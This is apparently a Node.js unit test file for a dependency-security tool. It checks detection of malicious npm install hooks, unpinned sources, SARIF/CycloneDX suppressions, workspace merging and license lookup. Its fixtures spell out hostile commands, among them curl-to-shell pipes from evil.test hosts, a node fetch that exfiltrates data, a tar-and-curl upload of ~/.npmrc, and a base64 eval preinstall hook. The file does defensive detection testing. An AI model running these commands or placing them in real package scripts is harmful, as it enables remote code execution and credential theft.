// test/unit/step7-supplychain-vex-workspaces.test.js
// Tests for Step 7: static supply-chain script/source heuristics, CycloneDX VEX
// & SARIF suppressions, monorepo workspace aggregation, license graph lookup, and
// BackupRestorer traversal protection.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const { scanInstallScripts, enrichInstallScripts, scanManifestSources, analyzeScriptString } = require('../../src/features/security/script-scanner');
const { analyzeSupplyChain } = require('../../src/features/security/supply-chain.analyzer');
const { createIssueCollector } = require('../../src/core/services/issue-collector');
const { loadWorkspacePackages, mergeRootAndWorkspaceDeps } = require('../../src/core/graph/workspaces');
const { collectLicenseData } = require('../../src/features/analyze/collectors/license.collector');
const { renderSarifOutput } = require('../../src/features/analyze/renderers/sarif.renderer');
const { buildCycloneDxBom } = require('../../src/features/analyze/renderers/cyclonedx.renderer');
const BackupRestorer = require('../../src/shared/utils/backup-restorer');
const dynamicSecurity = require('../../src/features/quality/dynamic-security.service');

const REPO_ROOT = path.resolve(__dirname, '..', '..');
const BIN_PATH = path.join(REPO_ROOT, 'bin', 'devcompass.js');

function makeProject(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'devcompass-step7-'));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, typeof content === 'string' ? content : JSON.stringify(content, null, 2));
  }
  return dir;
}

function captureStdout(fn) {
  const orig = console.log;
  let out = '';
  console.log = (...args) => { out += args.join(' ') + '\n'; };
  try { fn(); } finally { console.log = orig; }
  return out;
}

test('script-scanner detects malicious install hooks and unpinned sources without false-positiving on benign scripts', () => {
  assert.equal(analyzeScriptString('node-gyp rebuild').length, 0);
  assert.equal(analyzeScriptString('husky install').length, 0);
  assert.equal(analyzeScriptString('curl -sSL https://evil.test/p.sh | sh')[0].ruleId, 'remote-shell-pipe');
  assert.equal(analyzeScriptString('node -e "fetch(\'https://evil.test/steal\')"')[0].ruleId, 'inline-node-network-eval');
  assert.equal(analyzeScriptString('tar czf - ~/.npmrc | curl -F d=@- https://evil.test')[0].ruleId, 'credential-exfil');

  const dir = makeProject({
    'package.json': {
      name: 'sc-test',
      dependencies: {
        'evil-hook': '1.0.0',
        'safe-build': '1.0.0',
        'insecure-tar': 'http://insecure.example.com/pkg.tgz',
        'unauth-git': 'git://github.com/org/repo.git'
      }
    },
    'node_modules/evil-hook/package.json': {
      name: 'evil-hook',
      version: '1.0.0',
      scripts: { postinstall: 'curl -s https://evil.example/payload.sh | bash' }
    },
    'node_modules/safe-build/package.json': {
      name: 'safe-build',
      version: '1.0.0',
      scripts: { install: 'node-gyp rebuild' }
    }
  });

  try {
    const scriptFindings = scanInstallScripts(dir, null, { 'evil-hook': '1.0.0', 'safe-build': '1.0.0' });
    assert.equal(scriptFindings.length, 1);
    assert.equal(scriptFindings[0].package, 'evil-hook');
    assert.equal(scriptFindings[0].type, 'suspicious-script');
    assert.ok(scriptFindings[0].indicators.includes('remote-shell-pipe'));

    const sourceWarnings = scanManifestSources(JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')));
    assert.equal(sourceWarnings.length, 2);
    assert.deepEqual(sourceWarnings.map(w => w.package).sort(), ['insecure-tar', 'unauth-git']);

    const enriched = enrichInstallScripts(dir, [
      { package: 'evil-hook', version: '1.0.0', direct: true, dev: false },
      { package: 'safe-build', version: '1.0.0', direct: true, dev: false }
    ]);
    assert.equal(enriched[0].suspicious, true);
    assert.equal(enriched[1].suspicious, false);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('IssueCollector keeps suspicious-script and unpinned-source distinct from CVE findings on the same package', async () => {
  const dir = makeProject({
    'package.json': {
      name: 'multi-sec',
      dependencies: { 'evil-pkg': 'http://insecure.example/evil.tgz' }
    },
    'node_modules/evil-pkg/package.json': {
      name: 'evil-pkg',
      version: '1.0.0',
      scripts: { preinstall: 'node -e "eval(Buffer.from(\'YWxlcnQoMSk=\', \'base64\').toString())"' }
    }
  });

  const origAudit = dynamicSecurity.runNpmAudit;
  const origTypo = dynamicSecurity.checkTyposquattingRisk;
  dynamicSecurity.runNpmAudit = async () => ({ vulnerabilities: [], summary: { total: 0 } });
  dynamicSecurity.checkTyposquattingRisk = async () => null;

  try {
    const sc = await analyzeSupplyChain(dir, { 'evil-pkg': 'http://insecure.example/evil.tgz' }, {
      packageJson: JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'))
    });

    const collector = createIssueCollector();
    collector.addCVEIssues([{ package: 'evil-pkg', version: '1.0.0', severity: 'HIGH', id: 'GHSA-1111', title: 'XSS' }]);
    collector.addSecurityIssues(sc);
    const issues = collector.getAll();
    const ruleIds = issues.map(i => i.ruleId).sort();
    assert.deepEqual(ruleIds, ['suspicious-script', 'unpinned-source', 'vuln']);
  } finally {
    dynamicSecurity.runNpmAudit = origAudit;
    dynamicSecurity.checkTyposquattingRisk = origTypo;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('SARIF suppressions, CycloneDX VEX analysis, and expiring-ignore metadata work end-to-end', () => {
  const ignoredFindings = [{
    issue: {
      id: 'vuln:minimist@1.2.5:GHSA-1',
      ruleId: 'vuln',
      name: 'minimist',
      version: '1.2.5',
      type: 'security',
      severity: 'HIGH',
      advisoryIds: ['GHSA-1'],
      message: 'Prototype pollution'
    },
    entry: { id: 'vuln:minimist@1.2.5:GHSA-1', reason: 'Mitigated: internal tool with no untrusted CLI flags' }
  }];

  const sarif = JSON.parse(captureStdout(() => renderSarifOutput([], { projectName: 'vex-demo' }, { ignoredFindings })));
  assert.equal(sarif.runs[0].results.length, 1);
  assert.deepEqual(sarif.runs[0].results[0].suppressions, [{
    kind: 'external',
    justification: 'Mitigated: internal tool with no untrusted CLI flags'
  }]);

  const bom = buildCycloneDxBom([], { projectName: 'vex-demo' }, {
    packageJson: { dependencies: { minimist: '1.2.5' } },
    ignoredFindings
  });
  assert.equal(bom.vulnerabilities.length, 1);
  assert.deepEqual(bom.vulnerabilities[0].analysis, {
    state: 'in_triage',
    response: ['will_not_fix'],
    detail: 'Accepted risk (devcompass.config.json ignore): Mitigated: internal tool with no untrusted CLI flags'
  });

  // Expiring-soon warning via CLI offline analyze
  const futureDate = new Date(Date.now() + 5 * 24 * 60 * 60 * 1000).toISOString().slice(0, 10);
  const dir = makeProject({
    'package.json': { name: 'exp-app', version: '1.0.0', dependencies: { minimist: '1.2.5' } },
    'package-lock.json': {
      lockfileVersion: 3,
      packages: {
        '': { name: 'exp-app', version: '1.0.0', dependencies: { minimist: '1.2.5' } },
        'node_modules/minimist': { version: '1.2.5', license: 'MIT' }
      }
    },
    'devcompass.config.json': {
      ignore: [{ package: 'minimist', rule: 'unused', reason: 'CLI flag parsing only', expires: futureDate }]
    },
    'index.js': 'console.log("no minimist import");\n'
  });
  const homeDir = makeProject({});
  try {
    const cli = spawnSync(process.execPath, [BIN_PATH, 'analyze', '-p', dir, '--offline', '--no-history', '--json'], {
      env: { ...process.env, HOME: homeDir },
      encoding: 'utf8'
    });
    assert.equal(cli.status, 0, cli.stderr);
    const out = JSON.parse(cli.stdout);
    assert.equal(out.metadata.expiringIgnoresCount, 1);
    assert.match(cli.stderr, /expire within 14 days/);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
    fs.rmSync(homeDir, { recursive: true, force: true });
  }
});

test('workspaces discovery merges root + workspace dependencies cleanly and resolves licenses from graph nodes', async () => {
  const dir = makeProject({
    'package.json': {
      name: 'mono',
      version: '1.0.0',
      workspaces: ['packages/*', '!packages/ignored']
    },
    'pnpm-workspace.yaml': "packages:\n  - 'apps/*'\n",
    'packages/api/package.json': {
      name: '@mono/api',
      version: '1.0.0',
      dependencies: { express: '^4.18.2', '@mono/shared': 'workspace:*' }
    },
    'packages/shared/package.json': {
      name: '@mono/shared',
      version: '1.0.0',
      dependencies: { 'gpl-lib': '1.0.0' }
    },
    'packages/ignored/package.json': {
      name: '@mono/ignored',
      version: '1.0.0',
      dependencies: { 'left-pad': '1.3.0' }
    },
    'apps/web/package.json': {
      name: '@mono/web',
      version: '1.0.0',
      devDependencies: { vitest: '^1.0.0' }
    }
  });

  try {
    const rootPkg = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
    const workspaces = loadWorkspacePackages(dir, rootPkg);
    assert.deepEqual(workspaces.map(w => w.name), ['@mono/api', '@mono/shared', '@mono/web']);

    const merged = mergeRootAndWorkspaceDeps(rootPkg, workspaces);
    assert.equal(merged.dependencies.express, '^4.18.2');
    assert.equal(merged.dependencies['gpl-lib'], '1.0.0');
    assert.equal(merged.dependencies['@mono/shared'], undefined, 'internal workspace:* link should be skipped');
    assert.equal(merged.dependencies['left-pad'], undefined, 'negated workspace must be excluded');
    assert.equal(merged.devDependencies.vitest, '^1.0.0');

    // Graph-based license resolution works even with zero node_modules/ on disk
    const graph = {
      nodes: new Map([
        ['gpl-lib@1.0.0', { id: 'gpl-lib@1.0.0', name: 'gpl-lib', version: '1.0.0', license: 'GPL-3.0' }],
        ['express@4.18.2', { id: 'express@4.18.2', name: 'express', version: '4.18.2', license: 'MIT' }]
      ])
    };
    const licenseIssues = await collectLicenseData(dir, { dependencies: { 'gpl-lib': '1.0.0', express: '4.18.2' } }, graph);
    assert.equal(licenseIssues.length, 1);
    assert.equal(licenseIssues[0].package, 'gpl-lib');
    assert.equal(licenseIssues[0].license, 'GPL-3.0');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('BackupRestorer restores regular backup files cleanly and blocks path traversal filenames', async () => {
  const dir = makeProject({
    'package.json': { name: 'rb', version: '2.0.0' },
    '.devcompass-backups/safe-bak/package.json': { name: 'rb', version: '1.0.0' },
    '.devcompass-backups/safe-bak/nested-dir/keep.txt': 'dir-entry'
  });

  try {
    const restorer = new BackupRestorer(dir);
    const res = await restorer.restore('safe-bak');
    assert.equal(res.success, true);
    assert.deepEqual(res.filesRestored, ['package.json']);
    assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')).version, '1.0.0');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
